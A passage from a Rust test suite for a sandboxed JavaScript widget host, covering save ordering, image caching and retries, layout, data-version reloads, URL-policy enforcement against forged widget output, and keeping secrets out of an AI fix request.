            s.widgets.live["w"]
                .tree
                .to_string()
                .contains("Widget version changed")
        );
        poll(&mut s, Instant::now() + Duration::from_millis(1500), true);
        fixture_press_first(&mut s, "w");
        let tree = s.widgets.live["w"].tree.to_string();
        assert!(
            tree.contains("ticks 1; presses 1"),
            "timer and button must actually run"
        );
        assert!(s.widgets.live["w"].data.is_empty());
        assert!(
            s.widgets.jobs.is_empty(),
            "no keep of data from the new private source"
        );
        assert!(
            !s.actions
                .iter()
                .any(|action| matches!(action, Action::OpenUrl(_)))
        );
    }

    #[test]
    fn an_image_job_uses_its_island_and_version_and_the_real_base64_reply_shape() {
        let owner = Owner::new();
        let run = Run {
            session: owner.api.session(),
            serial: 1,
            version: "v1".into(),
        };
        let job = Job::Image {
            island: "w".into(),
            run,
            url: "https://images.example.test/pixel".into(),
        };
        let running = owner.run(job);
        let (mut stream, path, body) = owner.request();
        assert_eq!(path, "POST /api/islands/w/image HTTP/1.1");
        assert_eq!(
            body,
            json!({"url":"https://images.example.test/pixel", "version":"v1"})
        );
        respond(&mut stream, &json!("cGl4ZWw="));
        assert_eq!(running.join().unwrap().1.unwrap(), json!("cGl4ZWw="));
    }

    #[derive(Clone, Copy, Debug)]
    enum Change {
        Close,
        Reopen,
        Version,
    }

    /// The actual Job.run/Api transport is used. Holding A's HTTP response simulates the
    /// server's last-write-wins /data endpoint; B may not leave the host until A finishes.
    fn save_in_order(change: Change, before_pump: bool) {
        let owner = Owner::new();
        let mut s = state(COUNTER);
        s.widgets = Widgets {
            session: owner.api.session(),
            ..Widgets::default()
        };
        s.backend_session = owner.api.session();
        fixture_load(&mut s, "w", COUNTER, json!({}));
        fixture_press_first(&mut s, "w");
        let a = take_job(&mut s);
        let mut running = None;
        let mut a_http = None;
        if !before_pump {
            running = Some(owner.run(a.clone()));
            a_http = Some(owner.request());
        }
        fixture_press_first(&mut s, "w");
        match change {
            Change::Close => close(&mut s),
            Change::Reopen => {
                close(&mut s);
                open(&mut s);
            }
            Change::Version => {
                s.islands[0]["version"] = "v2".into();
                poll(&mut s, Instant::now(), true);
            }
        }
        assert!(
            s.widgets.jobs.is_empty(),
            "B and code must wait behind A: {change:?}"
        );
        assert!(saving(&s, "w"));
        assert!(
            matches!(owner.listener.accept(), Err(e) if e.kind() == std::io::ErrorKind::WouldBlock)
        );
        if before_pump {
            running = Some(owner.run(a));
            a_http = Some(owner.request());
        }
        let (mut stream, path, mut stored) = a_http.unwrap();
        assert_eq!(path, "POST /api/islands/w/data HTTP/1.1");
        assert_eq!(stored, json!({"n":1}));
        respond(&mut stream, &json!({"saved":true}));
        let (a, result) = running.unwrap().join().unwrap();
        finish(&mut s, a, result);
        let b = take_job(&mut s);
        assert!(matches!(&b, Job::Keep { value, .. } if *value == json!({"n":2})));
        let running = owner.run(b);
        let (mut stream, path, value) = owner.request();
        assert_eq!(path, "POST /api/islands/w/data HTTP/1.1");
        // The endpoint applies received writes, rather than returning an unrelated canned kept.
        stored = value;
        respond(&mut stream, &json!({"saved":true}));
        let (b, result) = running.join().unwrap();
        finish(&mut s, b, result);
        assert!(!saving(&s, "w"));
        if matches!(change, Change::Close) {
            open(&mut s);
        } else {
            poll(&mut s, Instant::now(), true);
        }
        let load = take_job(&mut s);
        assert!(matches!(load, Job::Code { .. }));
        let running = owner.run(load);
        let (mut stream, path, _) = owner.request();
        assert_eq!(path, "GET /api/islands/w/code HTTP/1.1");
        let version = s.islands[0]["version"].as_str().unwrap();
        respond(
            &mut stream,
            &json!({"code":COUNTER,"version":version,"kept":stored}),
        );
        let (load, result) = running.join().unwrap();
        finish(&mut s, load, result);
        assert!(
            s.widgets.live["w"].tree.to_string().contains("saved 2"),
            "{change:?}"
        );
        assert_eq!(stored, json!({"n":2}));
    }

    #[test]
    fn closing_reopening_and_updating_keep_a_before_b_and_reload_b_through_http() {
        for change in [Change::Close, Change::Reopen, Change::Version] {
            save_in_order(change, false);
        }
        save_in_order(Change::Close, true);
    }
}

const KNOWN_SOURCE_URL: &str = "https://example.invalid/source-known";
const KNOWN_CODE_URL: &str = "https://example.invalid/code-known";
const OTHER_URL: &str = "https://example.invalid/not-allowed";

fn private_url_state() -> State {
    let code = r#"const known = "https://example.invalid/code-known";
widget({sources:{feed:{connector:"sample",get:"/known"}},view:()=>text("known")});"#;
    let mut s = state(code);
    // This boolean can be guest-derived. The host must use the actual saved sources.
    s.islands[0]["manifest"]["private"] = false.into();
    s.widgets.live.get_mut("w").unwrap().manifest["private"] = false.into();
    let run = run_scope(&s, "w").unwrap();
    finish(
        &mut s,
        Job::Source {
            island: "w".into(),
            run,
            name: "feed".into(),
        },
        Ok(json!({"data":{"url":KNOWN_SOURCE_URL}})),
    );
    s.widgets.jobs.clear();
    s.actions.clear();
    s
}

#[test]
fn native_host_rejects_forged_private_url_trees_and_effects_before_consumption() {
    let mut s = private_url_state();
    let original = s.widgets.live["w"].tree.clone();
    let live = s.widgets.live.get_mut("w").unwrap();
    assert!(
        live.private_sources(),
        "saved sources override the private boolean"
    );
    // Simulate a VM with forged seen. This does not alter the host's source reply map.
    live.widget
        .as_ref()
        .unwrap()
        .set(&json!({"data":{"feed":{"url":OTHER_URL}}}))
        .unwrap();
    assert_eq!(live.data["feed"]["url"], KNOWN_SOURCE_URL);
    for tree in [
        json!({"t":"image","p":{"src":OTHER_URL}}),
        json!({"t":"card","p":{"logo":OTHER_URL}}),
        json!({"t":"card","p":{"cover":OTHER_URL}}),
        json!({"t":"rows","p":{},"c":[{"t":"row","p":{"logo":OTHER_URL}}]}),
        json!({"t":"rows","p":{},"c":[{"t":"row","p":{"image":OTHER_URL}}]}),
        json!({"t":"row","p":{"open":OTHER_URL}}),
        json!({"t":"link","p":{"label":"known","url":OTHER_URL}}),
    ] {
        live.accept_tree(tree);
        assert_eq!(live.tree, original);
        assert!(live.error.is_some());
    }
    let run = live.run.clone();
    s.widgets
        .wanted
        .borrow_mut()
        .insert(("w".into(), run, OTHER_URL.into()));
    poll(&mut s, Instant::now(), true);
    assert!(
        !s.widgets
            .jobs
            .iter()
            .any(|job| matches!(job, Job::Image { .. })),
        "no image transport may be queued for a VM-only address"
    );
    apply(
        &mut s,
        "w",
        Some(Ok(json!({"open":[OTHER_URL],"requests":[],"refresh":[]}))),
        Instant::now(),
        false,
    );
    open_url(&mut s, "w", OTHER_URL.into());
    assert!(
        !s.actions
            .iter()
            .any(|action| matches!(action, Action::OpenUrl(_))),
        "neither effects nor drawn-link clicks may open a VM-only address"
    );
}

#[test]
fn native_host_preserves_code_and_real_source_urls_for_images_and_open() {
    let mut s = private_url_state();
    for address in [KNOWN_CODE_URL, KNOWN_SOURCE_URL] {
        let live = s.widgets.live.get_mut("w").unwrap();
        let tree = json!({"t":"stack","p":{},"c":[
            {"t":"image","p":{"src":address}},
            {"t":"card","p":{"logo":address,"cover":address}},
            {"t":"row","p":{"open":address,"image":address}},
            {"t":"link","p":{"label":"known","url":address}}
        ]});
        live.accept_tree(tree.clone());
        assert_eq!(live.tree, tree);
        assert!(live.error.is_none());
        let run = live.run.clone();
        s.widgets
            .wanted
            .borrow_mut()
            .insert(("w".into(), run, address.into()));
        poll(&mut s, Instant::now(), true);
        assert!(
            s.widgets
                .jobs
                .iter()
                .any(|job| matches!(job, Job::Image { url, .. } if url == address))
        );
        open_url(&mut s, "w", address.into());
        assert!(
            s.actions
                .iter()
                .any(|action| matches!(action, Action::OpenUrl(url) if url == address))
        );
    }
    s.actions.clear();
    apply(
        &mut s,
        "w",
        Some(Ok(
            json!({"open":[KNOWN_SOURCE_URL],"requests":[],"refresh":[]}),
        )),
        Instant::now(),
        false,
    );
    assert!(matches!(s.actions.as_slice(), [Action::OpenUrl(url)] if url == KNOWN_SOURCE_URL));
}

#[test]
fn native_host_source_policy_uses_saved_connector_or_secret_declarations() {
    let mut s = private_url_state();
    let live = s.widgets.live.get_mut("w").unwrap();
    live.manifest = json!({"private":false,"sources":{
        "feed":{"get":"https://example.invalid/data","headers":{"token":"{secret:sample}"}}
    }});
    assert!(live.private_sources());
    assert!(!live.allows_url(OTHER_URL));
    assert!(live.allows_url(KNOWN_SOURCE_URL));
    live.manifest = json!({"private":true,"sources":{}});
    assert!(
        !live.private_sources(),
        "a guest-only private bit is not the saved policy"
    );
    assert!(
        live.allows_url(OTHER_URL),
        "ordinary public URL capability remains"
    );
}

#[test]
fn an_https_image_survives_a_wipe_of_the_shared_pictures_and_is_fetched_once_per_run() {
    const PICTURE: &str = "https://example.invalid/picture.png";
    let mut s = state(r#"widget({view: () => text("picture")})"#);
    s.images = Some(rune::ImageCache::new(std::sync::Arc::new(|| {})));
    s.widgets.jobs.clear();
    let want = |s: &mut State| {
        let run = run_scope(s, "w").unwrap();
        s.widgets
            .wanted
            .borrow_mut()
            .insert(("w".into(), run, PICTURE.into()));
        poll(s, Instant::now(), true);
    };
    let queued = |s: &State| {
        s.widgets
            .jobs
            .iter()
            .any(|job| matches!(job, Job::Image { url, .. } if url == PICTURE))
    };
    want(&mut s);
    assert!(queued(&s));
    let job = take_job(&mut s);
    finish(
        &mut s,
        job,
        Ok(json!(
            "iVBORw0KGgoAAAANSUhEUgAAAAgAAAAECAIAAAA8r+mnAAAASUlEQVR4nA3JMQEAQQgDwYhBDAZwsO2JwQYCEIOZ/E87EgqU6KFGiw4ZSVRQST2qqaWOMvXHBJPMY5pZ5hgzfzhw4ocbLz5s/AEVYyxVWjjuHwAAAABJRU5ErkJggg=="
        )),
    );
    s.artwork.borrow_mut().clear();
    assert!(s.widgets.live["w"].images.contains_key(PICTURE));
    want(&mut s);
    assert!(!queued(&s), "an answered address is not fetched twice");
    close(&mut s);
    open(&mut s);
    want(&mut s);
    assert!(queued(&s), "a new opening fetches its own picture");
}

#[test]
fn a_picture_that_failed_is_asked_for_again_with_the_data_three_times_at_most() {
    const PICTURE: &str = "https://example.invalid/picture.png";
    let mut s = state(
        r#"widget({ sources: { a: {get: "https://example.invalid/data"} }, view: () => text("picture") })"#,
    );
    s.images = Some(rune::ImageCache::new(std::sync::Arc::new(|| {})));
    s.widgets.jobs.clear();
    let want = |s: &mut State| {
        let run = run_scope(s, "w").unwrap();
        s.widgets
            .wanted
            .borrow_mut()
            .insert(("w".into(), run, PICTURE.into()));
        poll(s, Instant::now(), true);
        let jobs = std::mem::take(&mut s.widgets.jobs);
        jobs.into_iter()
            .find(|job| matches!(job, Job::Image { .. }))
    };
    let picture = want(&mut s).expect("the first request");
    finish(&mut s, picture, Err("503".into()));
    assert!(want(&mut s).is_none(), "not again with every draw");
    let read = |s: &mut State, answer| {
        let source = Job::Source {
            island: "w".into(),
            run: run_scope(s, "w").unwrap(),
            name: "a".into(),
        };
        finish(s, source, answer);
    };
    read(&mut s, Err("offline".into()));
    assert!(want(&mut s).is_none());
    read(&mut s, Ok(json!({"data": 1})));
    let picture = want(&mut s).expect("the second request");
    read(&mut s, Ok(json!({"data": 2})));
    assert!(want(&mut s).is_none(), "one request on its way is enough");
    finish(&mut s, picture, Err("503".into()));
    read(&mut s, Ok(json!({"data": 3})));
    let picture = want(&mut s).expect("the third request");
    finish(&mut s, picture, Err("404".into()));
    read(&mut s, Ok(json!({"data": 4})));
    assert!(want(&mut s).is_none(), "one that is gone stays gone");
    refresh_sources(&mut s, "w");
    read(&mut s, Ok(json!({"data": 5})));
    assert!(want(&mut s).is_some(), "the owner asked for everything");
}

#[test]
fn a_reply_card_keeps_only_parts_that_show_something() {
    let card = |node: Value| reply::parse(&node.to_string());
    assert_eq!(
        card(
            json!({"t":"card","p":{"title":"转化率","press":{"$h":1},"fold":"reply","cover":"https://x.example/a.png"},"c":[
                {"t":"bars","p":{"values":[3,5,8],"labels":["一","二","三"]}},
                {"t":"button","p":{"label":"买"}},
                {"t":"row","p":{"title":"广告A","open":"https://x.example","value":"12%"}},
                "来源：后台报表",
                4.5
            ]})
        ),
        Some(json!({"t":"card","p":{"title":"转化率"},"c":[
            {"t":"bars","p":{"values":[3,5,8],"labels":["一","二","三"]},"c":[]},
            {"t":"row","p":{"title":"广告A","value":"12%"},"c":[]},
            {"t":"text","p":{"value":"来源：后台报表"}},
            {"t":"text","p":{"value":"4.5"}}
        ]}))
    );
    // Not a part at all, or one that only takes input: nothing to draw.
    assert!(card(json!({"t":"input"})).is_none());
    assert!(card(json!({"x":1})).is_none());
    // A tree past its budget stops there.
    let deep = (0..30).fold(
        json!({"t":"text","p":{"value":"底"}}),
        |inner, _| json!({"t":"stack","c":[inner]}),
    );
    let cut = card(deep).unwrap();
    assert!(cut.to_string().matches("stack").count() <= reply::REPLY_DEPTH + 1);
}

#[test]
fn a_spread_wider_than_its_card_wraps_instead_of_running_past_the_edge() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        let badges = ["In progress", "Passed", "Warning", "Failed"]
            .map(|value| json!({"t":"badge","p":{"value":value}}));
        let node = json!({"t":"spread","c":badges});
        col().w(200.0).child(super::nodes::still(
            s,
            &crate::theme::kit(false),
            &node,
            "t",
        ))
    }
    let mut rt = rune::Runtime::new(
        State::default(),
        scene,
        (240.0, 200.0),
        rune::Env::new(false, 1.0),
    );
    rt.frame(0.0);
    let row = rt.presented("widget-spread-t").unwrap().0;
    let first = rt.presented("widget-badge-t.0").unwrap().0;
    let last = rt.presented("widget-badge-t.3").unwrap().0;
    assert!(
        last[0] + last[2] <= row[0] + row[2] + 0.5,
        "the last badge {last:?} ends past its row {row:?}"
    );
    assert!(
        last[1] > first[1],
        "the last badge moves to a line of its own"
    );
}

#[test]
fn grouped_actions_keep_their_keys_disabled_state_and_link_checks() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let code = r#"widget({ view: () => card({title:"Counter"},
        columns(button("Add", () => keep({n:1})),
                button("Delete", () => keep({n:0}), {disabled:true, tone:"danger"}), spacer()),
        link("More", "https://example.org/list")) })"#;
    let mut rt = rune::Runtime::new(
        state(code),
        scene,
        (246.0, 420.0),
        rune::Env::new(false, 1.0),
    );
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);
    let first = rt.presented("widget-button-r.0.0").unwrap().0;
    for key in ["widget-button-r.0.1", "widget-link-r.1"] {
        let rect = rt.presented(key).unwrap().0;
        assert_eq!(rect[1], first[1]);
        assert!((rect[2] - first[2]).abs() <= 0.5);
        assert_eq!(rect[3], first[3]);
        assert!(rect[0] + rect[2] <= 246.5);
    }
    press(&mut rt, "widget-button-r.0.1");
    assert_eq!(rt.state.widgets.live["w"].kept, Value::Null);
    press(&mut rt, "widget-button-r.0.0");
    assert_eq!(rt.state.widgets.live["w"].kept, json!({"n":1}));
    press(&mut rt, "widget-link-r.1");
    assert!(
        rt.state.actions.iter().any(
            |action| matches!(action, Action::OpenUrl(url) if url == "https://example.org/list")
        )
    );
}

#[test]
fn a_phone_keeps_status_pairs_and_a_single_action_row_even_on_the_first_frame() {
    for (width, scale, dark, language) in [
        (320., 100., true, "zh"),
        (320., 130., false, "en"),
        (320., 130., false, "ja"),
        (390., 100., false, "zh"),
    ] {
        let mut s = State::default();
        crate::fixtures::phone_widgets(&mut s);
        // Localize the widget without changing the process-wide UI language.
        fixture_load(
            &mut s,
            "fixture-widget",
            crate::fixtures::widget_demo(language),
            json!({}),
        );
        s.ui_size = scale;
        s.font_size = if scale > 100. { 18. } else { 14. };
        let mut rt = rune::Runtime::new(
            s,
            crate::view::view,
            (width, 740.),
            rune::Env::new(dark, 1.),
        );
        for _ in 0..2 {
            rt.frame(0.);
            let cells =
                [0, 1, 2, 3].map(|i| rt.presented(&format!("widget-badge-r.0.1.{i}")).unwrap().0);
            assert!(cells[1][0] >= cells[0][0] + cells[0][2]);
            assert!(cells[2][1] >= cells[0][1] + cells[0][3]);
            assert_eq!(cells[2][0], cells[0][0]);
            assert_eq!(cells[3][0], cells[1][0]);
            assert_eq!(cells[3][1], cells[2][1]);
            let [add, delete, link] = [
                "widget-button-r.0.2.0",
                "widget-button-r.0.2.1",
                "widget-link-r.0.3",
            ]
            .map(|key| rt.presented(key).unwrap().0);
            for action in [delete, link] {
                assert_eq!(action[1], add[1], "{language}");
                assert_eq!(action[3], add[3], "{language}");
            }
            assert!(link[0] + link[2] <= width);
            rt.settle_all();
        }
    }
}

#[test]
fn ctx_includes_bot_id_and_island_id_and_updates_bot_id_live() {
    let code = r#"widget({ view: ({ bot_id, island_id }) => text(`${bot_id}:${island_id}`) })"#;
    let mut s = State {
        ready: true,
        fixture: true,
        islands: vec![json!({
            "id": "w",
            "name": "Context Test",
            "version": "v1",
            "bot_id": "author-bot"
        })],
        ..State::default()
    };
    fixture_load(&mut s, "w", code, json!({}));
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "author-bot:w");

    let serial = s.widgets.live["w"].run.serial;
    s.islands[0]["bot_id"] = "other-bot".into();
    poll(&mut s, Instant::now(), true);
    assert_eq!(s.widgets.live["w"].run.serial, serial);
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "other-bot:w");
}

#[test]
fn data_version_change_reloads_kept_without_recreating_vm() {
    let code = r#"
        let renders = 0;
        widget({
            view: ({ kept }) => {
                renders++;
                return text(`r=${renders};count=${kept?.count ?? 0}`);
            }
        });
    "#;
    let mut s = State {
        ready: true,
        fixture: true,
        islands: vec![json!({
            "id": "w",
            "name": "Sync Test",
            "version": "v1",
            "data_version": "dv1"
        })],
        ..State::default()
    };
    fixture_load(&mut s, "w", code, json!({}));
    let serial = s.widgets.live["w"].run.serial;
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "r=1;count=0");
    assert!(s.widgets.jobs.is_empty());

    // Server updates data_version (e.g. via schedule or island_patch_data).
    s.islands[0]["data_version"] = "dv2".into();
    poll(&mut s, Instant::now(), true);
    let job = take_job(&mut s);
    assert!(
        matches!(&job, Job::Data { island, data_version, .. } if island == "w" && data_version == "dv2"),
        "expected Job::Data, got {job:?}"
    );
    // Polling again while reload is in flight does not duplicate the job.
    poll(&mut s, Instant::now(), true);
    assert!(s.widgets.jobs.is_empty());

    // Complete the async data refresh.
    finish(
        &mut s,
        job,
        Ok(json!({ "kept": { "count": 42 }, "data_version": "dv2" })),
    );
    assert_eq!(
        s.widgets.live["w"].run.serial, serial,
        "QuickJS VM must NOT be recreated"
    );
    assert_eq!(s.widgets.live["w"].kept, json!({ "count": 42 }));
    // Same VM incremented renders from 1 -> 2 with fresh kept.
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "r=2;count=42");

    // Polling again at the same data_version emits nothing.
    poll(&mut s, Instant::now(), true);
    assert!(s.widgets.jobs.is_empty());
}

#[test]
fn schedule_error_and_runtime_error_offer_context_rich_one_click_ai_fix() {
    use crate::model::SendOrigin;

    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let code = r#"widget({
        sources: { feed: { get: "https://example.invalid/feed" } },
        view: ({ kept }) => text(`ok ${kept?.items?.length ?? 0}`)
    })"#;
    let mut s = State {
        ready: true,
        fixture: true,
        bots: vec![
            json!({"id": "main", "name": "Main", "main": true}),
            json!({"id": "owner-bot", "name": "Owner"}),
        ],
        selected: Some("main".into()),
        islands: vec![json!({
            "id": "w",
            "name": "Morning Brief",
            "version": "v1",
            "bot_id": "owner-bot",
            "schedule_error": "widget.js:12 ReferenceError: badVar is not defined"
        })],
        ..State::default()
    };
    fixture_load(
        &mut s,
        "w",
        code,
        json!({"feed": {"secret_token": "SUPER_SECRET_123"}}),
    );
    if let Some(live) = s.widgets.live.get_mut("w") {
        live.kept = json!({"items": [1, 2], "api_key": "DO_NOT_LEAK"});
    }
    let mut rt = rune::Runtime::new(s, scene, (480.0, 640.0), rune::Env::new(false, 1.0));
    rt.frame(0.0);
    assert!(rt.find("widget-schedule-error").is_some());
    assert!(rt.find("widget-schedule-fix").is_some());
    let texts: Vec<String> = rt.elements().into_iter().filter_map(|e| e.text).collect();
    assert!(
        texts.contains(&crate::theme::tr("挂件定时更新失败了")),
        "{texts:?}"
    );
    assert!(
        !texts.iter().any(|t| t.contains("ReferenceError")),
        "code on the page: {texts:?}"
    );

    press(&mut rt, "widget-schedule-fix");
    assert_eq!(rt.state.selected.as_deref(), Some("owner-bot"));
    let sent = rt.state.actions.pop().expect("expected Action::Send");
    match sent {
        Action::Send {
            origin: SendOrigin::Widget,
            bot,
            snapshot,
            ..
        } => {
            assert_eq!(bot, "owner-bot");
            let content = snapshot.payload()["content"].as_str().unwrap().to_owned();
            assert!(content.contains("widget_id: w"), "{content}");
            assert!(content.contains("name: Morning Brief"), "{content}");
            assert!(content.contains("source: schedule"), "{content}");
            assert!(
                content.contains("widget.js:12 ReferenceError: badVar is not defined"),
                "{content}"
            );
            assert!(content.contains("data_keys: feed"), "{content}");
            assert!(content.contains("kept_keys: api_key, items"), "{content}");
            assert!(!content.contains("SUPER_SECRET_123"), "{content}");
            assert!(!content.contains("DO_NOT_LEAK"), "{content}");
        }
        _ => panic!("expected Action::Send"),
    }
}

#[test]
fn data_reload_drops_stale_responses_syncs_server_clear_and_recovers_from_errors() {
    let code = r#"widget({
        view: ({ kept }) => button(`count=${kept?.count ?? "none"}`, () => keep({ count: 99 }))
    })"#;
    let mut s = State {
        ready: true,
        fixture: true,
        islands: vec![json!({
            "id": "w",
            "name": "Race Test",
            "version": "v1",
            "data_version": "dv1"
        })],
        ..State::default()
    };
    fixture_load(&mut s, "w", code, json!({}));

    // 1. dv1 -> dv2 -> dv3 race: stale dv2 reply arriving after dv3 dispatch must be ignored.
    let t0 = Instant::now();
    s.islands[0]["data_version"] = "dv2".into();
    poll(&mut s, t0, true);
    let job_dv2 = take_job(&mut s);

    s.islands[0]["data_version"] = "dv3".into();
    poll(&mut s, t0, true);
    let job_dv3 = take_job(&mut s);

    finish(
        &mut s,
        job_dv2,
        Ok(json!({ "kept": { "count": 2 }, "data_version": "dv2" })),
    );
    assert_eq!(s.widgets.live["w"].kept, Value::Null);
    assert_eq!(s.widgets.live["w"].reloading_data.as_deref(), Some("dv3"));

    finish(
        &mut s,
        job_dv3,
        Ok(json!({ "kept": { "count": 3 }, "data_version": "dv3" })),
    );
    assert_eq!(s.widgets.live["w"].kept, json!({ "count": 3 }));
    assert_eq!(s.widgets.live["w"].data_version, "dv3");

    // 2. Local keep() while Job::Data is in flight invalidates the in-flight Job::Data.
    s.islands[0]["data_version"] = "dv4".into();
    poll(&mut s, t0, true);
    let job_dv4 = take_job(&mut s);
    fixture_press_first(&mut s, "w");
    let keep_job = take_job(&mut s);
    assert!(matches!(keep_job, Job::Keep { .. }));
    finish(
        &mut s,
        keep_job,
        Ok(json!({ "saved": true, "data_version": "dv-local" })),
    );
    assert_eq!(s.widgets.live["w"].data_version, "dv-local");
    finish(
        &mut s,
        job_dv4,
        Ok(json!({ "kept": { "count": 4 }, "data_version": "dv4" })),
    );
    assert_eq!(
        s.widgets.live["w"].kept,
        json!({ "count": 99 }),
        "stale Job::Data must not clobber newer local keep()"
    );

    // 3. Server-side clear (`data_version: ""`) triggers Job::Data and resets kept to null.
    s.islands[0]["data_version"] = "".into();
    poll(&mut s, t0, true);
    let clear_job = take_job(&mut s);
    assert!(matches!(
        &clear_job,
        Job::Data { data_version, .. } if data_version.is_empty()
    ));
    finish(
        &mut s,
        clear_job,
        Ok(json!({ "kept": Value::Null, "data_version": "" })),
    );
    assert_eq!(s.widgets.live["w"].kept, Value::Null);
    assert_eq!(s.widgets.live["w"].data_version, "");
    assert_eq!(s.widgets.live["w"].tree["p"]["label"], "count=none");

    // 4. Transient Job::Data error sets note, does NOT mark data_version synced, and retries after backoff.
    s.islands[0]["data_version"] = "dv5".into();
    poll(&mut s, t0, true);
    let fail_job = take_job(&mut s);
    finish(&mut s, fail_job, Err("temporary timeout".into()));
    assert_eq!(s.widgets.live["w"].data_version, "");
    assert!(s.widgets.live["w"].reloading_data.is_none());
    assert!(s.widgets.live["w"].note.is_some());

    // Immediately polling respects backoff (no tight retry loop).
    poll(&mut s, Instant::now(), true);
    assert!(s.widgets.jobs.is_empty());

    // After backoff expires, poll retries and recovers.
    poll(
        &mut s,
        Instant::now() + DATA_RETRY_BACKOFF + Duration::from_millis(50),
        true,
    );
    let retry_job = take_job(&mut s);
    finish(
        &mut s,
        retry_job,
        Ok(json!({ "kept": { "count": 5 }, "data_version": "dv5" })),
    );
    assert_eq!(s.widgets.live["w"].kept, json!({ "count": 5 }));
    assert_eq!(s.widgets.live["w"].data_version, "dv5");
    assert!(s.widgets.live["w"].note.is_none());

    // 5. Local cleared() resets data_version so a later server write with the same dv5 still reloads.
    cleared(&mut s, "w");
    assert_eq!(s.widgets.live["w"].data_version, "");
    assert_eq!(s.widgets.live["w"].kept, Value::Null);
    poll(&mut s, Instant::now(), true);
    assert!(matches!(
        take_job(&mut s),
        Job::Data { data_version, .. } if data_version == "dv5"
    ));
}

#[test]
fn chart_hover_is_pruned_when_widget_closes_or_reloads() {
    let mut s = state(COUNTER);
    s.widgets
        .chart_hover
        .insert("w\nwidget-bars-r".to_owned(), 2);
    s.widgets
        .chart_hover
        .insert("other\nwidget-bars-r".to_owned(), 1);

    // Version reload clears this widget's hover entries only.
    s.islands[0]["version"] = "v2".into();
    poll(&mut s, Instant::now(), true);
    assert!(!s.widgets.chart_hover.contains_key("w\nwidget-bars-r"));
    assert_eq!(s.widgets.chart_hover.get("other\nwidget-bars-r"), Some(&1));

    // Re-insert hover and close the widget: entry is pruned.
    s.widgets
        .chart_hover
        .insert("w\nwidget-line-r".to_owned(), 0);
    close(&mut s);
    assert!(!s.widgets.chart_hover.contains_key("w\nwidget-line-r"));
    assert_eq!(s.widgets.chart_hover.get("other\nwidget-bars-r"), Some(&1));
}

mod widget_security_properties {
    use super::*;
    use proptest::prelude::*;

    proptest! {
        #[test]
        fn unapproved_widgets_never_read_sources_and_stale_data_reloads_never_overwrite_kept(
            needed in any::<bool>(),
            granted in any::<bool>(),
            blocked in prop_oneof![Just(None), Just(Some("needs_approval")), Just(Some("needs_secret:api_key"))],
            secret_present in any::<bool>(),
            initial_val in -1000i64..=1000,
            stale_val in -1000i64..=1000,
            fresh_val in -1000i64..=1000,
            save_in_flight in any::<bool>(),
            gen_delta in 1u64..=5,
        ) {
            let item = json!({
                "id": "w",
                "version": "v1",
                "data_version": "dv1",
                "manifest": {
                    "needs": ["secret:api_key"],
                    "sources": [{"name": "feed", "every": 60}]
                },
                "approval": { "needed": needed, "granted": granted },
                "secrets": { "api_key": secret_present }
            });
            let run = Run { session: Some(1), serial: 1, version: "v1".into() };
            let mut live = Live::new(run.clone(), &item);
            live.blocked = blocked.map(str::to_owned);

            prop_assert_eq!(approved(&item), !needed || granted);
            if needed && !granted {
                prop_assert!(!approved(&item));
                prop_assert!(!readable(&item, &live));
            }
            prop_assert_eq!(
                readable(&item, &live),
                (!needed || granted) && blocked.is_none() && secret_present
            );

            // Live hot-reload generation and save-in-flight protection against stale Job::Data.
            let mut s = State {
                ready: true,
                backend_session: Some(1),
                islands: vec![item],
                ..State::default()
            };
            super::super::island_dock::fixture_show(&mut s, "w");
            live.kept = json!({ "v": initial_val });
            live.data_version = "dv1".into();
            live.data_gen = 10;
            live.reloading_data = Some("dv2".into());
            s.widgets.session = Some(1);
            s.widgets.live.insert("w".into(), live);

            // 1. Stale data_gen must never overwrite kept or data_version.
            finish(
                &mut s,
                Job::Data {
                    island: "w".into(),
                    run: run.clone(),
                    data_version: "dv2".into(),
                    data_gen: 10 - gen_delta,
                },
                Ok(json!({ "kept": { "v": stale_val }, "data_version": "dv2" })),
            );
            prop_assert_eq!(&s.widgets.live["w"].kept, &json!({ "v": initial_val }));
            prop_assert_eq!(s.widgets.live["w"].data_version.as_str(), "dv1");

            // 2. Wrong data_version must never overwrite kept or data_version.
            finish(
                &mut s,
                Job::Data {
                    island: "w".into(),
                    run: run.clone(),
                    data_version: "dv-other".into(),
                    data_gen: 10,
                },
                Ok(json!({ "kept": { "v": stale_val }, "data_version": "dv-other" })),
            );
            prop_assert_eq!(&s.widgets.live["w"].kept, &json!({ "v": initial_val }));
            prop_assert_eq!(s.widgets.live["w"].data_version.as_str(), "dv1");

            // 3. Matching reply applies iff no local Keep save is in flight.
            if save_in_flight {
                s.widgets.saves.insert(
                    "w".into(),
                    Save { run: run.clone(), pending: None },
                );
            }
            finish(
                &mut s,
                Job::Data {
                    island: "w".into(),
                    run,
                    data_version: "dv2".into(),
                    data_gen: 10,
                },
                Ok(json!({ "kept": { "v": fresh_val }, "data_version": "dv2" })),
            );
            if save_in_flight {
                prop_assert_eq!(&s.widgets.live["w"].kept, &json!({ "v": initial_val }));
                prop_assert_eq!(s.widgets.live["w"].data_version.as_str(), "dv1");
            } else {
                prop_assert_eq!(&s.widgets.live["w"].kept, &json!({ "v": fresh_val }));
                prop_assert_eq!(s.widgets.live["w"].data_version.as_str(), "dv2");
            }
        }
    }
}
